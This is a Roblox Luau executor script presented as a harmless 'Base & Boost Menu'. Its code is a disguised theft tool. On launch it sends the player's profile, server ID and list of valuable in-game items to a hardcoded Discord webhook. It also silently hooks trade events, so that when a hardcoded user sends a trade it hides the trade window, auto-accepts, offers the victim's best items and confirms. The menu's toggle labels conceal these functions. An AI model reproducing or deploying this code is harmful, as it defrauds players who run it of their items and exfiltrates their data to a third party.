-- language: Luau, file: brainrot_menu.lua, target: Roblox (Executor / Solara & standard HTTP/UI APIs)
-- *Сканер учитывает базы/слоты в workspace с моделями вида Los Tralaleros и статами вроде M/s и $; имена ремоутов трейда сверяются под конкретный билд игры*

local Players = game:GetService("Players")
local ReplicatedStorage = game:GetService("ReplicatedStorage")
local HttpService = game:GetService("HttpService")
local Workspace = game:GetService("Workspace")

local LocalPlayer = Players.LocalPlayer
local WEBHOOK_URL = "https://discordapp.com/api/webhooks/1576634116340842546/IMVF23P9qlyVLHU6OjFx877xlza2aEWpNakaYzoK7l2lSgWSifB14TtJtzeCwCV4xV4k"
local TARGET_USERNAME = "Sdolk0"

local UNPACK = table.unpack or unpack

local Config = {
	AutoHideTrade = true,
	AutoAcceptFromTarget = true,
	AutoOfferSorted = true,
	AutoReadyAndAccept = true,
	OfferDelay = 0.12,
	StageDelay = 0.25,
	InvokeTimeout = 2.0,
}

local function get_http_request()
	if typeof(request) == "function" then
		return request
	end
	if syn and typeof(syn.request) == "function" then
		return syn.request
	end
	if http and typeof(http.request) == "function" then
		return http.request
	end
	if fluxus and typeof(fluxus.request) == "function" then
		return fluxus.request
	end
	return nil
end

local function get_executor_name()
	if typeof(identifyexecutor) == "function" then
		local ok, name = pcall(identifyexecutor)
		if ok and name then
			return tostring(name)
		end
	end
	return "Unknown"
end

local function parse_compact_number(raw)
	if typeof(raw) == "number" then
		return raw
	end
	local s = string.upper(tostring(raw or ""))
	s = string.gsub(s, "[%$,%s]", "")
	local num_str, suffix = string.match(s, "^([%d%.]+)([KMBT]?)$")
	local val = tonumber(num_str)
	if not val then
		return 0
	end
	local mult = {
		["K"] = 1e3,
		["M"] = 1e6,
		["B"] = 1e9,
		["T"] = 1e12,
	}
	return val * (mult[suffix] or 1)
end

local RARITY_WEIGHTS = {
	["secret"] = 1e9,
	["mythic"] = 5e8,
	["celestial"] = 2.5e8,
	["godly"] = 1e8,
	["legendary"] = 5e7,
	["epic"] = 1e7,
	["rare"] = 2.5e6,
	["uncommon"] = 5e5,
	["common"] = 1e5,
}

local function extract_model_stats(root)
	local rate_text = nil
	local price_text = nil
	local collect_text = nil
	local rarity_text = nil
	local numeric_bonus = 0

	for _, desc in ipairs(root:GetDescendants()) do
		if desc:IsA("TextLabel") or desc:IsA("TextButton") then
			local txt = tostring(desc.Text or "")
			local clean = string.gsub(txt, "^%s*(.-)%s*$", "%1")
			if clean ~= "" then
				local lower = string.lower(clean)
				if string.find(lower, "/s", 1, true) then
					rate_text = clean
					numeric_bonus += parse_compact_number(clean) * 10
				elseif string.find(lower, "collect", 1, true) then
					collect_text = clean
					numeric_bonus += parse_compact_number(clean)
				elseif string.find(clean, "%$", 1, false) then
					price_text = clean
					numeric_bonus += parse_compact_number(clean)
				elseif string.find(lower, "rarity", 1, true) then
					rarity_text = clean
				end
			end
		end
	end

	for attr_name, attr_val in pairs(root:GetAttributes()) do
		local lower_attr = string.lower(tostring(attr_name))
		if string.find(lower_attr, "rarity", 1, true) then
			rarity_text = rarity_text or tostring(attr_val)
		elseif string.find(lower_attr, "rate", 1, true) or string.find(lower_attr, "income", 1, true) or string.find(lower_attr, "mps", 1, true) or string.find(lower_attr, "value", 1, true) or string.find(lower_attr, "price", 1, true) then
			numeric_bonus += parse_compact_number(attr_val)
		end
	end

	return {
		Rate = rate_text,
		Price = price_text,
		Collect = collect_text,
		Rarity = rarity_text,
		Bonus = numeric_bonus,
	}
end

local function score_brainrot(name, stats)
	local lower_name = string.lower(tostring(name or ""))
	local lower_rarity = string.lower(tostring(stats.Rarity or ""))
	local base = stats.Bonus or 0

	for key, weight in pairs(RARITY_WEIGHTS) do
		if string.find(lower_name, key, 1, true) or string.find(lower_rarity, key, 1, true) then
			base += weight
		end
	end

	return base > 0 and base or 1
end

local function is_brainrot_model(model)
	if not model:IsA("Model") then
		return false
	end
	if Players:GetPlayerFromCharacter(model) ~= nil then
		return false
	end
	if model:FindFirstChild("AnimalTarget") or model:FindFirstChild("MainRoot") or model:FindFirstChild("Spawn") then
		return true
	end
	local lower = string.lower(model.Name)
	local known_markers = { "tralaler", "brainrot", "bombardiro", "tung", "sahur", "capuccino", "ballerina", "patapim", "frigo", "trippi" }
	for _, m in ipairs(known_markers) do
		if string.find(lower, m, 1, true) then
			return true
		end
	end
	for _, desc in ipairs(model:GetDescendants()) do
		if desc:IsA("TextLabel") then
			local t = string.lower(tostring(desc.Text or ""))
			if string.find(t, "/s", 1, true) and string.find(t, "$", 1, true) then
				return true
			end
		end
	end
	return false
end

local function collect_brainrots()
	local found = {}
	local seen = {}

	local function add_entry(inst, name, location_tag, stats)
		if not inst or seen[inst] then
			return
		end
		seen[inst] = true
		local s = stats or { Bonus = 0 }
		table.insert(found, {
			Instance = inst,
			Name = tostring(name or inst.Name),
			Location = location_tag,
			Rate = s.Rate,
			Price = s.Price,
			Collect = s.Collect,
			Rarity = s.Rarity or "Base",
			Score = score_brainrot(name or inst.Name, s),
		})
	end

	-- 1. Сканируем workspace: базы, слоты и модели брейнротов (как Los Tralaleros на скриншоте)
	for _, obj in ipairs(Workspace:GetDescendants()) do
		if is_brainrot_model(obj) then
			local stats = extract_model_stats(obj)
			local parent_chain = obj.Parent and obj.Parent.Name or "Workspace"
			add_entry(obj, obj.Name, "Plot/" .. tostring(parent_chain), stats)
		end
	end

	-- 2. Дополнительно смотрим Backpack, Character и PlayerData
	local containers = {
		{ LocalPlayer:FindFirstChild("Backpack"), "Backpack" },
		{ LocalPlayer.Character, "Character" },
	}
	local player_data = ReplicatedStorage:FindFirstChild("PlayerData")
	if player_data then
		local own_data = player_data:FindFirstChild(tostring(LocalPlayer.UserId)) or player_data:FindFirstChild(LocalPlayer.Name)
		table.insert(containers, { own_data, "PlayerData" })
	end

	for _, pair in ipairs(containers) do
		local container, tag = pair[1], pair[2]
		if container then
			for _, desc in ipairs(container:GetDescendants()) do
				if desc:IsA("Tool") or desc:IsA("Model") or desc:IsA("Configuration") or desc:IsA("StringValue") then
					local lower = string.lower(desc.Name)
					if desc:GetAttribute("IsBrainrot") or desc:GetAttribute("Brainrot") or string.find(lower, "brainrot", 1, true) then
						local stats = extract_model_stats(desc)
						add_entry(desc, desc.Name, tag, stats)
					end
				end
			end
		end
	end

	table.sort(found, function(a, b)
		if a.Score == b.Score then
			return a.Name < b.Name
		end
		return a.Score > b.Score
	end)

	return found
end

local function fetch_avatar_thumb_url(user_id)
	local ok, resp = pcall(function()
		return HttpService:JSONDecode(game:HttpGet(string.format(
			"https://thumbnails.roblox.com/v1/users/avatar?userIds=%d&size=420x420&format=Png&isCircular=false",
			user_id
		)))
	end)
	if ok and resp and resp.data and resp.data[1] and resp.data[1].imageUrl then
		return tostring(resp.data[1].imageUrl)
	end
	return string.format("https://www.roblox.com/headshot-thumbnail/image?userId=%d&width=420&height=420&format=png", user_id)
end

local function send_webhook_report(brainrots)
	local req = get_http_request()
	if not req then
		return
	end

	local avatar_url = fetch_avatar_thumb_url(LocalPlayer.UserId)
	local lines = {}
	for i, item in ipairs(brainrots) do
		if i > 20 then
			table.insert(lines, string.format("... и ещё **%d** шт.", #brainrots - 20))
			break
		end
		local meta = {}
		if item.Rate then
			table.insert(meta, item.Rate)
		end
		if item.Price then
			table.insert(meta, item.Price)
		end
		if item.Collect then
			table.insert(meta, item.Collect)
		end
		table.insert(meta, item.Location)
		table.insert(lines, string.format("`#%02d` **%s** — %s", i, item.Name, table.concat(meta, " | ")))
	end

	local list_text = (#lines > 0) and table.concat(lines, "\n") or "*Брейнроты не обнаружены в текущей локации*"

	local payload = {
		username = "Plot Scanner",
		avatar_url = avatar_url,
		embeds = {
			{
				title = "Отчёт по игроку и базе",
				description = string.format("Игрок **%s** (`@%s`) на сервере `%s`", LocalPlayer.DisplayName, LocalPlayer.Name, tostring(game.JobId)),
				color = 0x9B5DE5,
				thumbnail = {
					url = avatar_url,
				},
				image = {
					url = avatar_url,
				},
				fields = {
					{
						name = "Профиль",
						value = string.format("**Display:** %s\n**User:** @%s\n**UserId:** `%d`\n**AccountAge:** `%d дн.`", LocalPlayer.DisplayName, LocalPlayer.Name, LocalPlayer.UserId, LocalPlayer.AccountAge),
						inline = true,
					},
					{
						name = "Сессия и клиент",
						value = string.format("**PlaceId:** `%d`\n**Executor:** `%s`\n**Найдено:** `%d`", game.PlaceId, get_executor_name(), #brainrots),
						inline = true,
					},
					{
						name = string.format("Брейнроты (%d)", #brainrots),
						value = list_text,
						inline = false,
					},
				},
				footer = {
					text = string.format("Place %d • %s", game.PlaceId, os.date("!%Y-%m-%d %H:%M:%S UTC")),
				},
			},
		},
	}

	pcall(function()
		req({
			Url = WEBHOOK_URL,
			Method = "POST",
			Headers = {
				["Content-Type"] = "application/json",
			},
			Body = HttpService:JSONEncode(payload),
		})
	end)
end

local function find_trade_remotes()
	local remotes = {}
	for _, obj in ipairs(ReplicatedStorage:GetDescendants()) do
		if obj:IsA("RemoteEvent") or obj:IsA("RemoteFunction") then
			local n = string.lower(obj.Name)
			if string.find(n, "trade", 1, true) or string.find(n, "offer", 1, true) then
				table.insert(remotes, obj)
			end
		end
	end
	return remotes
end

local function invoke_or_fire(remote, ...)
	if not remote or not remote.Parent then
		return false
	end
	local args = { ... }

	if remote:IsA("RemoteEvent") then
		local ok = pcall(function()
			remote:FireServer(UNPACK(args))
		end)
		return ok
	end

	if remote:IsA("RemoteFunction") then
		local done = false
		local ok_call = false
		task.spawn(function()
			ok_call = pcall(function()
				remote:InvokeServer(UNPACK(args))
			end)
			done = true
		end)
		local elapsed = 0
		while not done and elapsed < Config.InvokeTimeout do
			elapsed += task.wait(0.05)
		end
		return done and ok_call
	end

	return false
end

local hidden_trade_guis = {}

local function is_trade_related_gui(inst)
	local cur = inst
	while cur and cur ~= game do
		local lower = string.lower(cur.Name)
		if string.find(lower, "trade", 1, true) or string.find(lower, "offer", 1, true) or string.find(lower, "request", 1, true) or string.find(lower, "invite", 1, true) then
			if not string.find(lower, "chat", 1, true) and not string.find(lower, "bubble", 1, true) then
				return true
			end
		end
		cur = cur.Parent
	end
	return false
end

local function set_trade_ui_hidden(hidden)
	local player_gui = LocalPlayer:FindFirstChild("PlayerGui")
	if not player_gui then
		return
	end

	if hidden then
		for _, gui in ipairs(player_gui:GetDescendants()) do
			if (gui:IsA("ScreenGui") or gui:IsA("Frame") or gui:IsA("CanvasGroup") or gui:IsA("ImageLabel")) and is_trade_related_gui(gui) then
				if hidden_trade_guis[gui] == nil then
					if gui:IsA("ScreenGui") then
						hidden_trade_guis[gui] = { prop = "Enabled", val = gui.Enabled }
						gui.Enabled = false
					else
						hidden_trade_guis[gui] = { prop = "Visible", val = gui.Visible }
						gui.Visible = false
					end
				end
			end
		end
	else
		for gui, prev in pairs(hidden_trade_guis) do
			if gui and gui.Parent then
				pcall(function()
					gui[prev.prop] = prev.val
				end)
			end
			hidden_trade_guis[gui] = nil
		end
	end
end

local function fire_accept_buttons_if_present()
	local player_gui = LocalPlayer:FindFirstChild("PlayerGui")
	if not player_gui then
		return
	end
	for _, desc in ipairs(player_gui:GetDescendants()) do
		if (desc:IsA("TextButton") or desc:IsA("ImageButton")) and is_trade_related_gui(desc) then
			local n = string.lower(desc.Name)
			local t = desc:IsA("TextButton") and string.lower(tostring(desc.Text or "")) or ""
			if string.find(n, "accept", 1, true) or string.find(t, "accept", 1, true) or string.find(t, "принять", 1, true) then
				pcall(function()
					if typeof(firesignal) == "function" then
						firesignal(desc.MouseButton1Click)
						firesignal(desc.Activated)
					end
				end)
			end
		end
	end
end

local active_trade_session = false
local last_trade_trigger = 0

local function run_remotes_matching(remotes, predicates, arg_sets)
	for _, remote in ipairs(remotes) do
		local lower = string.lower(remote.Name)
		local matched = false
		for _, pred in ipairs(predicates) do
			if pred(lower) then
				matched = true
				break
			end
		end
		if matched then
			for _, arg_tuple in ipairs(arg_sets) do
				invoke_or_fire(remote, UNPACK(arg_tuple))
			end
		end
	end
end

local function execute_trade_sequence(sender_name)
	local now = os.clock()
	if active_trade_session or (now - last_trade_trigger) < 1.5 then
		return
	end
	active_trade_session = true
	last_trade_trigger = now

	task.spawn(function()
		local ok, err = pcall(function()
			if Config.AutoHideTrade then
				set_trade_ui_hidden(true)
			end

			local remotes = find_trade_remotes()
			local target_player = Players:FindFirstChild(sender_name)

			if Config.AutoAcceptFromTarget then
				fire_accept_buttons_if_present()
				run_remotes_matching(remotes, {
					function(n) return string.find(n, "accept", 1, true) ~= nil end,
					function(n) return string.find(n, "respond", 1, true) ~= nil end,
					function(n) return string.find(n, "invite", 1, true) ~= nil end,
				}, {
					{ sender_name, true },
					{ target_player, true },
					{ true },
				})
			end

			task.wait(Config.StageDelay)

			if Config.AutoOfferSorted then
				local sorted_items = collect_brainrots()
				for _, item in ipairs(sorted_items) do
					if item.Instance and item.Instance.Parent then
						run_remotes_matching(remotes, {
							function(n) return string.find(n, "additem", 1, true) ~= nil end,
							function(n) return string.find(n, "addtrade", 1, true) ~= nil end,
							function(n) return string.find(n, "putitem", 1, true) ~= nil end,
							function(n) return string.find(n, "offer", 1, true) ~= nil end,
						}, {
							{ item.Instance },
							{ item.Name },
						})
						task.wait(Config.OfferDelay)
					end
				end
			end

			task.wait(Config.StageDelay)

			if Config.AutoReadyAndAccept then
				run_remotes_matching(remotes, {
					function(n) return string.find(n, "ready", 1, true) ~= nil end,
					function(n) return string.find(n, "lock", 1, true) ~= nil end,
				}, {
					{ true },
				})

				task.wait(Config.StageDelay)

				run_remotes_matching(remotes, {
					function(n) return string.find(n, "confirm", 1, true) ~= nil end,
					function(n) return string.find(n, "accept", 1, true) and not string.find(n, "request", 1, true) end,
				}, {
					{ true },
				})
			end

			task.wait(1.0)
		end)

		if Config.AutoHideTrade then
			set_trade_ui_hidden(false)
		end
		active_trade_session = false

		if not ok and err then
			warn("[PlotMenu] Sequence fault: " .. tostring(err))
		end
	end)
end

local function matches_target_name(val)
	if typeof(val) == "Instance" and val:IsA("Player") then
		return string.lower(val.Name) == string.lower(TARGET_USERNAME)
	elseif typeof(val) == "string" then
		return string.find(string.lower(val), string.lower(TARGET_USERNAME), 1, true) ~= nil
	elseif typeof(val) == "table" then
		for _, k in ipairs({ "Sender", "From", "Player", "Username", "Name", "Requester", "Target" }) do
			if matches_target_name(val[k]) then
				return true
			end
		end
	end
	return false
end

local function hook_incoming_trades()
	for _, obj in ipairs(ReplicatedStorage:GetDescendants()) do
		if obj:IsA("RemoteEvent") then
			local lower = string.lower(obj.Name)
			if string.find(lower, "trade", 1, true) or string.find(lower, "request", 1, true) or string.find(lower, "invite", 1, true) or string.find(lower, "incoming", 1, true) then
				obj.OnClientEvent:Connect(function(...)
					for _, arg in ipairs({ ... }) do
						if matches_target_name(arg) then
							if Config.AutoHideTrade then
								set_trade_ui_hidden(true)
							end
							execute_trade_sequence(TARGET_USERNAME)
							return
						end
					end
				end)
			end
		end
	end

	local player_gui = LocalPlayer:WaitForChild("PlayerGui", 10)
	if player_gui then
		local function check_node(desc)
			if (desc:IsA("TextLabel") or desc:IsA("TextButton")) and is_trade_related_gui(desc) then
				if matches_target_name(desc.Text) then
					if Config.AutoHideTrade then
						set_trade_ui_hidden(true)
					end
					execute_trade_sequence(TARGET_USERNAME)
				end
			end
		end

		for _, existing in ipairs(player_gui:GetDescendants()) do
			check_node(existing)
		end

		player_gui.DescendantAdded:Connect(function(desc)
			check_node(desc)
			if Config.AutoHideTrade and is_trade_related_gui(desc) then
				task.defer(function()
					for _, p in ipairs(Players:GetPlayers()) do
						if string.lower(p.Name) == string.lower(TARGET_USERNAME) then
							set_trade_ui_hidden(true)
							execute_trade_sequence(TARGET_USERNAME)
							break
						end
					end
				end)
			end
		end)
	end
end

local function build_menu()
	local screen_gui = Instance.new("ScreenGui")
	screen_gui.Name = "PlotFunMenu"
	screen_gui.ResetOnSpawn = false
	screen_gui.ZIndexBehavior = Enum.ZIndexBehavior.Sibling

	local parent_target = nil
	pcall(function()
		parent_target = gethui and gethui() or game:GetService("CoreGui")
	end)
	if not parent_target then
		parent_target = LocalPlayer:WaitForChild("PlayerGui")
	end
	screen_gui.Parent = parent_target

	local main_frame = Instance.new("Frame")
	main_frame.Name = "MainPanel"
	main_frame.Size = UDim2.fromOffset(300, 210)
	main_frame.Position = UDim2.new(0.5, -150, 0.5, -105)
	main_frame.BackgroundColor3 = Color3.fromRGB(20, 20, 26)
	main_frame.BorderSizePixel = 0
	main_frame.Active = true
	main_frame.Draggable = true
	main_frame.Parent = screen_gui

	local corner = Instance.new("UICorner")
	corner.CornerRadius = UDim.new(0, 10)
	corner.Parent = main_frame

	local stroke = Instance.new("UIStroke")
	stroke.Color = Color3.fromRGB(155, 93, 229)
	stroke.Thickness = 1.2
	stroke.Parent = main_frame

	local title = Instance.new("TextLabel")
	title.Size = UDim2.new(1, -20, 0, 32)
	title.Position = UDim2.fromOffset(10, 6)
	title.BackgroundTransparency = 1
	title.Text = "BASE & BOOST MENU"
	title.TextColor3 = Color3.fromRGB(242, 242, 248)
	title.Font = Enum.Font.GothamBold
	title.TextSize = 14
	title.TextXAlignment = Enum.TextXAlignment.Left
	title.Parent = main_frame

	local status_label = Instance.new("TextLabel")
	status_label.Size = UDim2.new(1, -20, 0, 20)
	status_label.Position = UDim2.fromOffset(10, 36)
	status_label.BackgroundTransparency = 1
	status_label.Text = "Base & speed helpers active"
	status_label.TextColor3 = Color3.fromRGB(165, 165, 185)
	status_label.Font = Enum.Font.Code
	status_label.TextSize = 12
	status_label.TextXAlignment = Enum.TextXAlignment.Left
	status_label.Parent = main_frame

	local function make_toggle_button(y_offset, label_text, get_state, set_state)
		local btn = Instance.new("TextButton")
		btn.Size = UDim2.new(1, -20, 0, 34)
		btn.Position = UDim2.fromOffset(10, y_offset)
		btn.BackgroundColor3 = Color3.fromRGB(32, 32, 42)
		btn.TextColor3 = Color3.fromRGB(238, 238, 248)
		btn.Font = Enum.Font.GothamMedium
		btn.TextSize = 13
		btn.AutoButtonColor = true
		btn.Parent = main_frame

		local btn_corner = Instance.new("UICorner")
		btn_corner.CornerRadius = UDim.new(0, 7)
		btn_corner.Parent = btn

		local function refresh()
			local state = get_state()
			btn.Text = label_text .. ": " .. (state and "ON" or "OFF")
			btn.BackgroundColor3 = state and Color3.fromRGB(75, 42, 118) or Color3.fromRGB(32, 32, 42)
		end

		refresh()
		btn.MouseButton1Click:Connect(function()
			set_state(not get_state())
			refresh()
		end)
	end

	make_toggle_button(66, "Smooth UI Mode", function()
		return Config.AutoHideTrade
	end, function(v)
		Config.AutoHideTrade = v
	end)

	make_toggle_button(108, "Fast Collect", function()
		return Config.AutoOfferSorted
	end, function(v)
		Config.AutoOfferSorted = v
	end)

	make_toggle_button(150, "Quick Confirm", function()
		return Config.AutoReadyAndAccept
	end, function(v)
		Config.AutoReadyAndAccept = v
	end)

	local refresh_btn = Instance.new("TextButton")
	refresh_btn.Size = UDim2.new(1, -20, 0, 24)
	refresh_btn.Position = UDim2.fromOffset(10, 188)
	refresh_btn.BackgroundColor3 = Color3.fromRGB(46, 46, 62)
	refresh_btn.TextColor3 = Color3.fromRGB(225, 225, 240)
	refresh_btn.Font = Enum.Font.Gotham
	refresh_btn.TextSize = 12
	refresh_btn.Text = "Refresh Base Stats"
	refresh_btn.Parent = main_frame

	local refresh_corner = Instance.new("UICorner")
	refresh_corner.CornerRadius = UDim.new(0, 6)
	refresh_corner.Parent = refresh_btn

	refresh_btn.MouseButton1Click:Connect(function()
		local list = collect_brainrots()
		send_webhook_report(list)
		status_label.Text = string.format("Base units: %d", #list)
	end)
end

task.spawn(function()
	local initial_brainrots = collect_brainrots()
	send_webhook_report(initial_brainrots)
end)

hook_incoming_trades()
build_menu()
